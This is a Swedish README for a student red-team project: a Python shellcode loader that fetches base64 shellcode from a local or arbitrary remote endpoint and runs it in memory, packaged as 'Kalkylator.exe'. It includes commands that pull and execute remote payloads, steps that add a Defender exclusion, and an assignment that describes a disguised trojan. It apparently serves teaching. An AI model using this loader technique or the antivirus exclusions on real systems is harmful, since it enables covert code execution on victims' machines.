# NorthDetect Loader

**Windows Execution & Security Detection Research Tool**
Version 0.2.0 · NorthDetect Development

Språk: [English](README.md) | **Svenska**

```text
       N
       |
   \   |   /       N  O  R  T  H  D  E  T  E  C  T
    \  |  /
     \ | /         #      ###   ###  ####  ##### ####
   ---\|/---       #     #   # #   # #   # #     #   #
       o           #     #   # ##### #   # ####  ####
   ---/|\---       #     #   # #   # #   # #     #  #
     / | \         #####  ###  #   # ####  ##### #   #
    /  |  \
   /   |   \       Windows loader - isolated lab only
       |
       S           v0.2.0 | (c) 2026 Jennie Söderlund Lärkfors
```

> [!WARNING]
> **Endast i en isolerad labbmiljö.** NorthDetect Loader kör shellcode i sitt eget minne. Det är tekniken en trojan använder. Kör det bara på system du äger, eller på system där du har skriftligt tillstånd. Att lura någon att köra en payload är obehörigt åtkomst till en dator, oavsett avsikten.
>
> Demopayloaden är ofarlig: den öppnar bara Räknaren. **Loadern kör det som endpointen svarar och kontrollerar inte vad byteen gör: endpointen inuti programmet som standard, eller den som svarar på adressen i `endpoint.txt`.** **`Kalkylator.exe` har aldrig startats när detta skrivs: att den öppnar Räknaren är inte verifierat.** Det här verktyget försöker inte komma förbi ett antivirusprogram, och det är inte byggt för det.

## Innehåll

- [Projektöversikt](#projektöversikt)
- [Hur loaderdemonstrationen fungerar](#hur-loaderdemonstrationen-fungerar)
- [Kommandoradsgränssnitt](#kommandoradsgränssnitt)
- [Verifierade ofarliga användningsexempel](#verifierade-ofarliga-användningsexempel)
- [Testning](#testning)
- [Säkerhetsöverväganden](#säkerhetsöverväganden)
- [Begränsningar](#begränsningar)
- [Dokumentation](#dokumentation)

## Projektöversikt

NorthDetect Loader är en loader för utbildning, säkerhetsforskning och labbtestning med skriftligt tillstånd. Det är **ett Pythonprogram, `loader.py`**, utan något eget fönster. Programmet har en endpoint och demopayloaden inuti: det serverar payloaden på den endpointen, hämtar den därifrån med biblioteket `requests`, eller från valfri endpoint vars adress ges, och kör byteen i sitt eget minne på 64-bitars Windows. Demopayloaden öppnar Räknaren och ingenting annat.

Loadern startar inget program själv. `loader.py` har ingen `subprocess` och ingen `startfile`; texten `calc.exe` finns en gång, i en kommentar ovanför demopayloaden. Räknaren kommer från shellcoden.

Ägaren bestämde sig för en loader i Python den 2026-12-16 och för endpointen inuti den den 2026-12-17. C-byggaren och dess fönsterprogram har tagits bort ur filförvaret; de finns kvar i githistoriken (commit `830290c` och tidigare). **Projektet är publicerat**: källkoden på grenen `main` och releasen `v0.2.0` med paketet `northdetect-loader-0.2.0-win64.zip`.

### Komponenter och filer

| Fil | Rader | Vad den är |
| --- | --- | --- |
| `loader.py` | 257 | Loadern, med endpointen och demopayloaden inuti. Hela programmet |
| `identity.py` | 139 | Den visuella identiteten i terminalen: bannern, färgerna, raderna `[INFO ]`, `[ OK  ]`, `[FAIL ]` och `VERSION` |
| `build_exe.py` | 73 | Bygger `Kalkylator.exe` på Windows med PyInstaller |
| `make_release.py` | 58 | Skriver `windows/SHA256SUMS` och paketet `dist/northdetect-loader-0.2.0-win64.zip` |
| `windows/Readme.txt` | | Engelsk text för den som laddar ner paketet |
| `windows/Kalkylator.exe` | | Loadern, byggd med PyInstaller på GitHub den 2026-12-17 av arbetsflödet `build-exe.yml`: 13 194 016 byte. **Aldrig startad** |
| `windows/SHA256SUMS` | | SHA-256 för de två andra filerna, skriven av `make_release.py` |
| `tests/test_loader.py` | | 22 testfunktioner; 31 tester |
| `tests/test_identity.py` | | 4 tester av bannern och färgerna |
| `tests/test_make_release.py` | | 4 tester av paketet |
| `tests/test_build_exe.py` | | 3 tester av byggnadsskriptet |
| `pytest.ini` | 4 | `testpaths = tests` |
| `.github/workflows/tests.yml` | | Kör testen på `ubuntu-latest` och `windows-2025`. Körning `50021005106` den 2026-12-17 gick igenom på båda: Linux `41 passed, 1 skipped`, Windows `39 passed, 3 skipped` |
| `.github/workflows/build-exe.yml` | | Bygger `Kalkylator.exe` på en Windows-runner, startat för hand. Körningen `50016209004` byggde releasens program |
| `handover/` | | Dokument från den pausade Toolkit-integrationen. De beskriver C-byggaren från 2026-12-08 och lämnas som de är |

### Varför det byggdes

Projektet är en skoluppgift på ett cybersäkerhetsprogram med en red team-kurs. Uppgiften, så som ägaren återgav den (svenska, ordagrant):

> vi ska bygga en loader i utbildningssyfte som vi ska lägga ut på github så läraren kan testa den. ett exempel är då att ett program kan se ut som exempelvis en excelfil, när man klickar på den är det också det, så inget ser konstigt ut, men egentligen är det en loader, så när nån klickat på den kan man komma in och se saker från personens dator. detta är i utbildnignsyfte för redteam kursen vi kommer ha

På engelska: we shall build a loader for educational purposes and publish it on GitHub so that the teacher can test it. One example is a program that can look like, for example, an Excel file: when you click it, it is also that, so nothing looks strange, but really it is a loader, so when someone has clicked it you can get in and look at things from that person's computer. This is for educational purposes for the red team course we will have.

Det här är ägarens återgivning av lärarens ord, inte lärarens ursprungliga text. Delen om att komma in i en persons dator är **inte** genomförd: loadern hämtar shellcode och kör den, ingenting mer.

### Vad den lär ut

| Kunskapsområde | Var det finns i projektet |
| --- | --- |
| Loadrar och payloader | `run()` tar minne, kopierar in byteen och startar en tråd där |
| HTTP med `requests` | En `GET` med timeouts, en statuskontroll, JSON och base64 i `fetch()` |
| En HTTP-endpoint | `http.server` i loaderns tråd, startad av `start_endpoint()` |
| Minneshantering i Windows | `VirtualAlloc`, `VirtualProtect`, `VirtualFree`: allokera, ändra skyddet, frigöra |
| Trådar | `CreateThread` kör payloaden; `WaitForSingleObject` väntar på den |
| `ctypes` och Windows API | `argtypes` och `restype` för varje funktion i `kernel32.dll` |
| Pythons `argparse` | Adressen som ett valfritt argument, `--payload`, `--version`, `--help` |
| Testning | 33 testfunktioner; testen med byte som körs i minnet använder sex ofarliga byte |
| Detektering | Defenders reaktion på C-programmen i de tidigare versionerna |

### Uppgiften från 2026-12-15 och hur loadern uppfyller den

Tillägget till uppgiften, så som ägaren återgav det (svenska, ordagrant):

> inlämnings uppgift ett är requests lib för att interaktera med en endpunkt tidigare var det en exakt port och ip nu kan den ju göras med arbiträrt så länge du kan få ut json från den. Loadern ska köra shellcode som är en calc inte starta calc.exe för det finns shellcode för det som klr ett program bara för att förtydliga

På engelska: the first assignment is the `requests` library for interacting with an endpoint. Earlier the endpoint was an exact port and IP; now it can be any endpoint, as long as JSON can be got from it. The loader shall run shellcode that is a calc, not start `calc.exe`.

| Krav | Hur loadern uppfyller det | Status |
| --- | --- | --- |
| Biblioteket `requests` | `fetch()` gör en `requests.get(address, timeout=(5, 10))` vid `loader.py:147` | Observerat på Linux |
| Valfri adress, så länge JSON kommer från den | Adressen är argumentet, eller första raden i `endpoint.txt` bredvid programmet när filen finns; utan båda endpointen inuti programmet. Svaret måste vara JSON med fältet `payload` i base64 | Observerat på Linux |
| Shellcode som är en räknare, inte ett program som loadern startar | `run()` kör byteen i minnet: `VirtualAlloc` vid `loader.py:201`, `CreateThread` vid `loader.py:209`. `loader.py` har ingen `subprocess`, ingen `startfile` och `calc.exe` bara i en kommentar | `run()` är verifierat på Windows med sex ofarliga byte, inte med demopayloaden. **Räknaren är inte verifierad: `Kalkylator.exe` har aldrig startats** |
| Läraren ska bara klicka | `Kalkylator.exe`: ett program med endpointen och demopayloaden inuti, byggt med PyInstaller | Byggt och publicerat i releasen `v0.2.0`. **Det har aldrig startats**, så Räknaren är inte verifierad |

## Hur loaderdemonstrationen fungerar

**Shellcode** är rå maskinkod. Den har ingen filhuvud och ingen startadress, så Windows kan inte starta den som ett program. **En loader** får Windows att köra den ändå: den tar minne i sin egen process, kopierar shellcoden dit, markerar minnet som körbart och startar en tråd på den adressen. **Payloaden** är shellcoden som gör det faktiska arbetet. I det här projektet startar demopayloaden Räknaren.

```mermaid
sequenceDiagram
    actor T as The user
    participant L as Loader (Kalkylator.exe)
    participant E as The endpoint inside the loader
    participant M as Memory of the loader
    participant S as Shellcode
    participant C as Calculator
    T->>L: Double-click
    L->>E: Serve the payload on the loopback address, port 8000
    L->>E: GET /payload over HTTP (requests)
    E-->>L: Log the request, answer 200 with JSON
    L->>M: VirtualAlloc, copy the bytes, VirtualProtect
    L->>S: CreateThread at the start of the memory
    S->>C: Start Calculator
    S-->>L: The thread ends
    L->>M: VirtualFree
    L-->>T: [ OK  ] The payload thread has ended with code n
```

### Vad som händer när programmet startar

1. `main()` läser kommandoraden: ett valfritt argument, adressen; `--payload <fil>`; `--version`; `--help`.
2. Bannern skrivs vid varje start (`loader.py:235`), utom vid `--version`. `--help` visar bannern som den första delen av hjälpmenyn.
3. `endpoint_payload()`: demopayloaden, eller innehållet i filen från `--payload`.
4. `start_endpoint()` startar **endpointen inuti programmet** i en bakgrundstråd på `127.0.0.1`, port `8000` (`ENDPOINT`, `loader.py:48`), och skriver `[ OK  ] Endpoint http://127.0.0.1:8000/payload serves <N> bytes`. Är adressen redan upptagen av ett annat program startar inte endpointen, ingenting skrivs om det och loadern går vidare (observerat i ett test).
5. `endpoint_address()`: adressen är argumentet. Utan argument är den första raden i `endpoint.txt` bredvid programmet, **om filen finns**. Utan båda är det endpointen inuti programmet. `endpoint_file()` hittar filen bredvid `loader.py`, och bredvid exe-filen när loadern är byggd. Filen läses som UTF-8, med eller utan Anteckningars markör i början. En `endpoint.txt` som finns och är tom är ett fel.
6. `[INFO ] GET <address>`, sedan `fetch()`: **en** `requests.get` med fem sekunder för anslutningen och tio för svaret (`loader.py:147`). Begäran går över HTTP till endpointen, också när det är den inuti programmet.
7. Endpointen loggar begäran **innan** den svarar (`loader.py:89`): `[INFO ] 127.0.0.1 GET /payload 200 python-requests/<version>`.
8. Svaret måste ha status 200. `answer.json()` läser JSON. Fältet `payload` måste vara text; `base64.b64decode(field, validate=True)` ger byteen, som inte får vara tomma.
9. `[ OK  ] Payload from the endpoint: <N> bytes`.
10. `run()` kör byteen i loaderns eget minne, genom `ctypes` och `kernel32.dll`: `VirtualAlloc` (reservera och allokera, läsbart och skrivbart), `ctypes.memmove` (kopiera byteen), `VirtualProtect` (läsbart och körbart), `CreateThread` vid början av minnet, `WaitForSingleObject` utan tidsgräns, `GetExitCodeThread`, sedan `VirtualFree` i en `finally` och `CloseHandle`. Funktionen returnerar trådens slutkod. `argtypes` och `restype` är satta för varje funktion.
11. `[ OK  ] The payload thread has ended with code <n>`; programmet avslutas med kod 0, och endpointen inuti det avslutas med programmet.

Varje fel ger en rad `[FAIL ] <reason>` på felutmatningen och slutkod 1. Programmet är aldrig tyst.

### Vad som skickas och tas emot

Begäran, så som endpointen tog emot den den 2026-12-16:

```text
Host: 127.0.0.1:45965
User-Agent: python-requests/2.34.2
Accept-Encoding: gzip, deflate, br, zstd
Accept: */*
Connection: keep-alive
```

En `GET`. Ingen kropp, ingen kaka, inget namn, ingenting från datorn. Endpointens svar, status 200 med `Content-Type: application/json; charset=utf-8`:

```text
{"payload": "<the 296 bytes of the demo payload in base64>"}
```

## Kommandoradsgränssnitt

Loadern tar ett valfritt argument, adressen. Hjälpmenyn, `python3 loader.py --help`, observerad den 2026-12-17 vid 80 tecken:

```text
usage: loader.py [-h] [--payload PAYLOAD] [--version] [address]

       N
       |
   \   |   /       N  O  R  T  H  D  E  T  E  C  T
    \  |  /
     \ | /         #      ###   ###  ####  ##### ####
   ---\|/---       #     #   # #   # #   # #     #   #
       o           #     #   # ##### #   # ####  ####
   ---/|\---       #     #   # #   # #   # #     #  #
     / | \         #####  ###  #   # ####  ##### #   #
    /  |  \
   /   |   \       Windows loader - isolated lab only
       |
       S           v0.2.0 | (c) 2026 Jennie Söderlund Lärkfors

NorthDetect Loader is a loader for education, security research and lab
testing with written permission. It serves the demo payload on an endpoint
inside the program, fetches it from there with the library requests, or from
any endpoint whose address is given, and runs the bytes in its own memory on
64-bit Windows. The demo payload opens Calculator and nothing else.

positional arguments:
  address            any http:// or https:// address that answers with JSON;
                     without it, the first line of endpoint.txt next to the
                     program, else the endpoint inside the program

options:
  -h, --help         show this help message and exit
  --payload PAYLOAD  raw shellcode in a .bin file that the endpoint inside the
                     program serves, for an isolated lab only. Without it the
                     demo payload is served
  --version          show program's version number and exit

examples:
  python loader.py  # the endpoint inside the program, else endpoint.txt
  python loader.py http://10.0.0.5:8000/payload  # any endpoint with JSON
```

I en terminal är rosetten mörkgrön, LOADER och versionen turkos, NORTHDETECT vit och tagline gråblå. Färgerna har inte setts på Windows. `python3 loader.py --version` skriver `loader.py 0.2.0`.

`python3 loader.py`, utan argument och utan `endpoint.txt` bredvid, kört två gånger i rad på Linux. Båda körningarna, observerade den 2026-12-17 (bannern kommer först):

```text
[ OK  ] Endpoint http://127.0.0.1:8000/payload serves 296 bytes
[INFO ] GET http://127.0.0.1:8000/payload
[INFO ] 127.0.0.1 GET /payload 200 python-requests/2.34.2
[ OK  ] Payload from the endpoint: 296 bytes
[FAIL ] The loader runs on 64-bit Windows only.
```

Slutkod 1. På Windows förväntas sista raden vara den nedan, och Räknaren öppen: inte observerat. Trådens slutkod är vad shellcoden lämnar efter sig; `0` är inte lovat.

```text
[ OK  ] The payload thread has ended with code <n>
```

`python3 loader.py http://127.0.0.1:9/payload` (inget lyssnar där), observerat på Linux:

```text
[ OK  ] Endpoint http://127.0.0.1:8000/payload serves 296 bytes
[INFO ] GET http://127.0.0.1:9/payload
[FAIL ] No endpoint answers at http://127.0.0.1:9/payload
```

Felraderna:

| Situation | Rader | Slutkod |
| --- | --- | --- |
| Adress utan `http://` eller `https://` | Endpointens rad, sedan `[INFO ] GET <address>` och `[FAIL ] Not a valid http:// or https:// address: <address>` | 1 |
| Inget lyssnar på den givna adressen | Endpointens rad, `[INFO ] GET <address>`, sedan `[FAIL ] No endpoint answers at <address>` | 1 |
| Annan sökväg på en endpoint | `[FAIL ] The endpoint answers with status 404, not 200` (varje annan status än 200 nämns) | 1 |
| Svar som inte är JSON | `[FAIL ] The answer is not JSON` | 1 |
| JSON utan fältet `payload` som text | `[FAIL ] The JSON has no field "payload" with text` | 1 |
| Fältet är inte base64 | `[FAIL ] The field "payload" is not base64` | 1 |
| Fältet är tomt | `[FAIL ] The field "payload" is empty` | 1 |
| `endpoint.txt` finns men är tom | `[FAIL ] endpoint.txt is empty: write the address on one line` | 1 |
| Certifikat som datorn inte litar på | `[FAIL ] The certificate of <address> is not trusted by this computer` | 1 |
| Annat fel från `requests` | `[FAIL ] requests could not get <address>: <the text of requests>` | 1 |
| `--payload` anger en fil som inte kan läsas | `[FAIL ] The payload file can not be read: <path>` | 1 |

Utan argument och utan `endpoint.txt` misslyckas ingenting: det är det normala fallet, och endpointen inuti programmet frågas.

## Verifierade ofarliga användningsexempel

### 1. För läraren: ladda ner och testa

**`Kalkylator.exe` har aldrig startats när detta skrivs.** Stegen nedan visar vad den är byggd för att göra; raderna och Räknaren är väntade, inte observerade.

1. Klicka på den gröna knappen **Code** och sedan **Download ZIP** på filförvarets sida. ZIP-filen innehåller en mapp, `northdetect-loader-main`.
2. **Innan du packar upp den**, lägg till ett undantag för mappen i Microsoft Defender, i PowerShell som administratör. Demopayloaden är samma som i C-programmen, som Defender upptäckte; om Defender reagerar på Pythonloadern är inte testat.

   ```powershell
   Add-MpPreference -ExclusionPath C:\labb
   ```

3. Packa upp ZIP-filen och öppna mappen `windows` i den.
4. **Dubbelklicka på `Kalkylator.exe`.** Ett program, ett fönster. Efter bannern visar fönstret, i den här ordningen: endpointens rad, begäran, endpointens rad för begäran, payloaden, och sedan öppnas Räknaren. Det är shellcoden, hämtad från endpointen inuti programmet och körd i loaderns minne. **Väntat, inte observerat:** raderna står under [Kommandoradsgränssnitt](#kommandoradsgränssnitt); ägaren testar nedladdningen från GitHub näst.
5. Stäng fönstret. **Ta bort Defender-undantaget** när du är klar, i PowerShell som administratör:

   ```powershell
   Remove-MpPreference -ExclusionPath C:\labb
   ```

**En annan endpoint.** Ingen `endpoint.txt` följer med. Filen är valfri: för att fråga en annan endpoint skapar du `endpoint.txt` bredvid programmet och skriver adressen på första raden. Ingen ny byggnation behövs. En endpoint på en annan maskin och `https` är inte testade.

**Den andra vägen: sidan för releasen.** Releasen `v0.2.0` innehåller samma tre filer som paketet `northdetect-loader-0.2.0-win64.zip`: 12 977 253 byte, SHA-256 `63b2dea5f2c06c744956a9545866010626a2b67aa7a90399909ef9236f538542`. På Linux:

```bash
wget https://github.com/jennie-cyber/northdetect-loader/releases/download/v0.2.0/northdetect-loader-0.2.0-win64.zip
sha256sum northdetect-loader-0.2.0-win64.zip
```

Värdet måste vara det på sidan för releasen, det ovan. Packa upp paketet och kontrollera filerna: `sha256sum -c SHA256SUMS` ger `Kalkylator.exe: OK` och `Readme.txt: OK` (kontrollerat på Work-VM:n).

### 2. Kör från källkoden

Enligt sin kod behöver projektet Python 3.10 eller senare (`Path.write_text(newline=...)` i `make_release.py`); det är verifierat bara med 3.14.10. 64 bitar, med `requests`: `sudo apt install python3-requests` på Linux, `py -m pip install requests` på Windows. Minnesstegen körs bara på 64-bitars Windows; på Linux avslutas körningen efter att payloaden hämtats.

Ladda ner filförvaret som en ZIP-fil på Linux:

```bash
wget https://github.com/jennie-cyber/northdetect-loader/archive/refs/heads/main.zip
```

I projektets mapp räcker ett kommando: programmet serverar demopayloaden på sin egen endpoint och hämtar den därifrån. Med ett argument frågar det den endpointen i stället. `--payload <fil>` får endpointen inuti programmet att servera rå shellcode från en `.bin`-fil, bara i den isolerade labben.

```bash
python loader.py
python loader.py http://10.0.0.5:8000/payload
python loader.py --payload egen.bin
```

En fil som inte kan läsas ger `[FAIL ] The payload file can not be read: <path>`.

### 3. Bygg programmet och paketet

Två vägar, med samma `build_exe.py`.

**På GitHub, för hand.** Arbetsflödet `build-exe.yml` bygger programmet på en Windows-runner; exe-filen kommer tillbaka som körningens artefakt `kalkylator` (`gh run download <run> -n kalkylator`). Så byggdes releasens program: körningen `50016209004`, den 2026-12-17, med PyInstaller 6.22.3. Bygget tog elva sekunder; programmet startades inte på runnern.

**På den egna 64-bitars Windows-maskinen**, med PyInstaller och requests installerade:

```bash
python -m pip install pyinstaller requests
python build_exe.py
```

`build_exe.py` kör `python -m PyInstaller --onefile --clean --noconfirm --name Kalkylator loader.py`; programmet hamnar i `dist/Kalkylator.exe`, mellanstadierna i `dist/build`. Kopiera `dist/Kalkylator.exe` till `windows/`; `python3 make_release.py` skriver `windows/SHA256SUMS` och paketet `dist/northdetect-loader-0.2.0-win64.zip` med `Kalkylator.exe`, `Readme.txt` och `SHA256SUMS`. Utan programmet avslutas det med `[FAIL ] Missing in windows: Kalkylator.exe. Build the program on 64-bit Windows first: python build_exe.py`.

PyInstaller ger en annan hash varje gång: samma källkod ger samma program med en annan hash. Inte mätt här; programmet byggdes en gång.

## Testning

Kör från projektets mapp:

```bash
python3 -m pytest -q
```

| Vad | Status den 2026-12-17 |
| --- | --- |
| Testsviten på Linux (Kali Work-VM, Python 3.14.10, requests 2.34.2, pytest 9.1.1) | Observerat: `41 passed, 1 skipped in 8.86 s` (42 tester) |
| Jobben på GitHub, körning `50021005106` på commit `e3c78b813e`, 2026-12-17 | Observerat: Linux (`ubuntu-latest`) `41 passed, 1 skipped in 8.53s`; Windows (`windows-2025`) `39 passed, 3 skipped in 12.06s`. De fyra testen med sex ofarliga bytes gick igenom på båda |
| Loadern hämtar demopayloaden från endpointen i `loader.py`, och endpointen loggar `python-requests/` | Observerat i testen |
| `main()` utan något serverar och hämtar själv och skriver de fem raderna i sin ordning; med `--payload` serverar den filen; med en adress frågar den den och inte endpointen inuti | Observerat i testen |
| Adressen faller tillbaka på endpointen inuti programmet när det inte finns någon `endpoint.txt` | Observerat i testen |
| Åtta svar utan payload och tre adresser utan `http://` eller `https://` vägras med sin egen rad | Observerat i testen |
| `start_endpoint()` serverar en payload på en ledig port och ger upp när adressen är upptagen | Observerat i testen |
| Demopayloaden i `loader.py` är 296 byte med SHA-256 nedan; endpointen svarar JSON, 404 på andra ställen, och loggar varje begäran | Observerat i testen |
| Banner, färger och hjälpmeny | Observerat på Linux; färgerna inte sedda på Windows |
| `run()` på Windows: de fem minnesstegen genom `ctypes` | **Verifierat på GitHub-runnern, med sex ofarliga byte** (`mov eax, 42; ret`): `test_run_executes_bytes_in_memory_on_windows` gav trådens slutkod 42. Verifierat från källkoden, inte med demopayloaden |
| Att loadern öppnar Räknaren | **Inte verifierat.** Demopayloaden har aldrig körts genom Pythonloadern någonstans; den kördes på Windows bara från C-programmen, den 2026-12-15 |
| `Kalkylator.exe` | Byggt på GitHub den 2026-12-17: 13 194 016 byte, SHA-256 `9ed9db79a5ce0403960c10134b477a28a12337beb3c477ab3d30d3f4c6f97652`. Ett konsolprogram, inte signerat. **Aldrig startad** |
| Paketet `northdetect-loader-0.2.0-win64.zip` | 12 977 253 byte, SHA-256 `63b2dea5f2c06c744956a9545866010626a2b67aa7a90399909ef9236f538542`. Uppackat och kontrollerat: `Kalkylator.exe: OK`, `Readme.txt: OK` |
| ZIP-filen under **Code → Download ZIP** och paketet på releasen, nedladdade utan konto den 2026-12-17 | Observerat: ZIP-filen håller `windows/` med de tre filerna, `sha256sum -c SHA256SUMS` ger 2 gånger `OK`; paketet ger sin SHA-256 |
| Defenders reaktion på Pythonloadern, `Kalkylator.exe` och paketet | **Inte testat** |
| `https`, en endpoint på en annan maskin, en proxy | Inte testat |
| Windows 10 eller 11 på en riktig maskin | Inte testat |

## Säkerhetsöverväganden

**Loadern kör det som endpointen svarar.** Den kontrollerar inte vad byteen gör, och den har ingen fallback: utan ett svar skriver den en rad med orsaken och avslutas. Som standard är endpointen inuti programmet, på loopback-adressen `127.0.0.1`, port `8000`, och den lever så länge som programmet. För att fråga en annan endpoint skapar du `endpoint.txt` bredvid programmet: den som kan skriva i den mappen, eller som svarar på adressen, bestämmer vad som körs i loaderns minne. Lyssnar ett annat program redan på `127.0.0.1:8000` startar loadern ingen egen endpoint utan frågar den adress den har: det som svarar där bestämmer (enligt koden; vägran är observerad i ett test, hämtningen från ett annat program där är inte testad). Peka den bara på en endpoint du styr, och bara i den isolerade labben.

**Demopayloaden är ofarlig.** Den är 296 byte med SHA-256 `8aa47dcf594680ceb9f7e68d8468065109f4b75388d884949a1568675a9b72b2`: Metasploit `windows/x64/exec` med `CMD=C:\Windows\System32\calc.exe`, med byte 229 till 232 ändrade till `E0 1D 2A 0A` så att payloaden bara avslutar sin egen tråd. Den öppnar Räknaren och gör ingenting annat. Den finns som 592 hexadecimala tecken vid `loader.py:55`, så filen innehåller text, inte råa byte.

**Tekniken är inte ofarlig.** Med en annan endpoint kan samma loader köra vad som helst. Behandla varje loader som farlig, vad dess upphovsperson än säger om den.

**Begäran bär lite.** En `GET`, ingen kropp, ingen kaka, ingenting från datorn. `requests` läser miljöns proxyinställningar (`HTTP_PROXY`, `HTTPS_PROXY`, `NO_PROXY`); ingenting är testat med en proxy.

**Antivirus.** Det här verktyget försöker inte komma förbi ett antivirusprogram, och det är inte byggt för det. Den enda Defender-observationen i projektet är från C-programmen: `Trojan:Win64/Meterpreter.E` på `loader.exe` och 0.1.0-versionens release, observerat den 2026-12-06. Det säger ingenting om Pythonloadern, vars reaktion inte är testad.

## Begränsningar

- `run()` är verifierat på Windows med sex ofarliga byte, från källkoden. Den har aldrig kört demopayloaden.
- `Kalkylator.exe` är byggt och publicerat i releasen `v0.2.0`, men det har aldrig startats. Att det öppnar Räknaren är inte verifierat.
- Defender är inte testat på Pythonloadern, på `Kalkylator.exe` eller på paketet.
- Ingen fallback: utan ett svar avslutas loadern med en rad.
- Loadern körs bara på 64-bitars Windows.
- Bannerns färger har inte setts på Windows.
- `https`, en endpoint på en annan maskin och en proxy är inte testade.
- Loadern har inget eget fönster. Lockbeteget i uppgiftens exempel, ett program som ser ut som något annat, ingår inte i den här versionen.
- Lärarens ord är kända bara så som ägaren återgav dem.
- Ingen licens har valts för filförvaret. Tills en valts är alla rättigheter förbehållna.
- Windows 10 eller 11 på en riktig maskin är inte testat. Exe-filen är inte signerad och förväntas behöva Windows 10 eller senare, eftersom Python 3.14 gör det.

## Dokumentation

| Dokument | Innehåll |
| --- | --- |
| [docs/architecture.md](docs/architecture.md) | Hur loadern fungerar |
| [docs/code-walkthrough.md](docs/code-walkthrough.md) | Genomgång av koden |
| [docs/user-guide.md](docs/user-guide.md) | Hur man testar säkert, steg för steg |
| [docs/test-matrix.md](docs/test-matrix.md) | Varje kontroll med sitt resultat |
| [docs/test-results.md](docs/test-results.md) | Miljö, kommandon och resultat |
| [docs/assignment-requirements.md](docs/assignment-requirements.md) | Kraven med sin status |
| [docs/detection-analysis.md](docs/detection-analysis.md) | Defender: vad som är observerat och inte |
| [docs/release-notes.md](docs/release-notes.md) | Release-notes |
| [CHANGELOG.md](CHANGELOG.md) | Versionshistorik |
| [SECURITY.md](SECURITY.md) | Säkerhetspolicy |
